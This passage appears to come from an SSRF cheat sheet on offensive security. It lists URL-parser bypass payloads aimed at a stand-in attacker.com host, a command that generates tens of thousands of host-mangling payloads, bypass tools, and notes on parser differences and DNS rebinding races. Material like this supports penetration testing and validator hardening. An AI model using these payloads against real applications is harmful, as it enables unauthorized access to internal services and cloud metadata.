https://{domain}@attacker.com
https://attacker.com%2523@victim
http://[fe80::1%25eth0]/
https://metadata/vulnerable/path#/expected/path
python3 ssrf_maker.py --allowed example.com --attacker attacker.com -A -o payloads.txt
```


## Tools
- Burp-Encode-IP (Burp extension for IP formatting bypasses)
- recollapse (regex/blacklist bypass variation generator)
- SSRF-PayloadMaker / ssrf_maker.py (generate 80k+ host-mangling payloads)
- PortSwigger URL validation bypass cheat sheet webapp
- NCC Group Singularity (browser DNS rebinding framework - note: NOT for the server-side validation race)
- silisoftware ipconverter.php


## Notes
- Payload MUST match the specific validator AND HTTP client the app uses; a bypass for one parser fails on another
- Server-side validation-to-fetch DNS rebinding is a race, distinct from browser same-origin rebinding; Singularity is not a drop-in
- Low TTL alone does not force a re-lookup if the client reuses a connection or resolver caches
- RFC 9844 obsoleted RFC 6874 zone-id URI syntax; not all parsers accept the %25 form


## Diagrams to review (not in text)
- `https://bugs.xdavidhu.me/assets/posts/2021-12-30-fixing-the-unfixable-story-of-a-google-cloud-ssrf/spec_difference.jpg` — Diagram of WHATWG vs RFC3986 URL parsing difference for the backslash-trick; open to see exactly which component (host vs path) each spec assigns the bytes after backslash
  https://bugs.xdavidhu.me/assets/posts/2021-12-30-fixing-the-unfixable-story-of-a-google-cloud-ssrf/spec_difference.jpg
- `../../images/image (600).png` — Claroty URL parsing confusion chart mapping how different languages/parsers handle ambiguous URL components; open to read the per-parser behavior matrix not restated in text
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (600).png


## Related
- cloud-ssrf.md (AWS IMDS over IPv6)
- SSRF DNS rebinding and CORS/SOP bypass
- gopher SSRF to RCE escalation

---

